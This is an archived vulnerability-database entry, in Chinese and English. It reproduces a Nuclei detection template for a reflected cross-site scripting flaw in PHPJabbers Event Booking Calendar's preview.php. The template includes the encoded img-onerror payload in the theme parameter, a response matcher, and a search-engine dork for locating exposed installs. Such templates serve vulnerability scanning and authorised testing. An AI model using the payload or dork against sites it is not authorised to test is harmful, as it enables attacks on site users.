---
title: 'phpjabbers-event-booking-xss: PHPJabbers Event Booking Calendar - Reflected XSS'
cve: ''
severity: 中危
type: ''
vendor: phpjabbers
product: php jabbers event booking
published: '2026-05-19'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/phpjabbers/phpjabbers-event-booking-xss.yaml
biupoc_url: https://poc.biu.life/ti/2_0m_bzyeM7Ro1bzHaBgVGnju_3Ftd6B69ieLDqvMfBiI4C2fKWczNqqGIVyW5pv71ANDLRwoBFQI1g4qlnyMQOGBS96VSd2NCXFTkUXHV8cLYYp0GAM2ILpP64
references:
- https://cxsecurity.com/issue/WLB-2026050008
- https://www.phpjabbers.com/event-booking-calendar/
- https://feedly.com/cve/vendors/phpjabbers
- https://www.exploit-db.com/exploits/51653
- https://vuldb.com/vuln/235957
- https://pentest-tools.com/vulnerabilities-exploits/phpjabbers-availability-booking-calendar-50-cross-site-scripting_2280
- https://nvd.nist.gov/vuln/detail/CVE-2023-51296
- https://sploitus.com/exploit?id=PACKETSTORM:176485
- https://pentest-tools.com/vulnerabilities-exploits/phpjabbers-event-booking-calendar-reflected-xss_29309
---

# phpjabbers-event-booking-xss: PHPJabbers Event Booking Calendar - Reflected XSS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2_0m_bzyeM7Ro1bzHaBgVGnju_3Ftd6B69ieLDqvMfBiI4C2fKWczNqqGIVyW5pv71ANDLRwoBFQI1g4qlnyMQOGBS96VSd2NCXFTkUXHV8cLYYp0GAM2ILpP64) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：php jabbers event booking
- **收录日期**：2026-05-19
- **PoC 状态**：Public

## 描述

Detected that PHPJabbers Event Booking Calendar contained a reflected cross-site scripting vulnerability in the preview.php endpoint

## PoC

```yaml
id: phpjabbers-event-booking-xss

info:
  name: PHPJabbers Event Booking Calendar - Reflected XSS
  author: 0x_Akoko
  severity: medium
  description: |
    Detected that PHPJabbers Event Booking Calendar contained a reflected cross-site scripting vulnerability in the preview.php endpoint
  reference:
    - https://cxsecurity.com/issue/WLB-2026050008
    - https://www.phpjabbers.com/event-booking-calendar/
  metadata:
    verified: true
    max-request: 2
    vendor: phpjabbers
    product: event-booking-calendar
    google-query: inurl:"event-booking-calendar" inurl:"preview.php"
  tags: phpjabbers,xss,reflected

http:
  - method: GET
    path:
      - "{{BaseURL}}/scripts/event-booking-calendar/preview.php?locale=1&hide=0&theme=theme1%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3Etest"
      - "{{BaseURL}}/preview.php?locale=1&hide=0&theme=theme1%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3Etest"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<img src=x onerror=alert(document.domain)>test")'
          - 'contains_any(body, "Event Booking Calendar", "PHPJabbers")'
          - 'contains(content_type, "text/html")'
        condition: and
# digest: 490a00463044022076f0df514dd6eb218449baddb4ac95428c942e1cf9b158b5fd126fe4993da5c902206d516ebd70bf05b33f5573d76883fd606850b7bd73304ba80cfcacb4fd30619b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_phpjabbers-event-booking-xss-phpjabbers-event-booking-calendar-reflected-xss.yaml`](../../pocs/2026/2026_phpjabbers-event-booking-xss-phpjabbers-event-booking-calendar-reflected-xss.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/phpjabbers/phpjabbers-event-booking-xss.yaml
- https://cxsecurity.com/issue/WLB-2026050008
- https://www.phpjabbers.com/event-booking-calendar/
- https://feedly.com/cve/vendors/phpjabbers
- https://www.exploit-db.com/exploits/51653
- https://vuldb.com/vuln/235957
- https://pentest-tools.com/vulnerabilities-exploits/phpjabbers-availability-booking-calendar-50-cross-site-scripting_2280
- https://nvd.nist.gov/vuln/detail/CVE-2023-51296
- https://sploitus.com/exploit?id=PACKETSTORM:176485
- https://pentest-tools.com/vulnerabilities-exploits/phpjabbers-event-booking-calendar-reflected-xss_29309
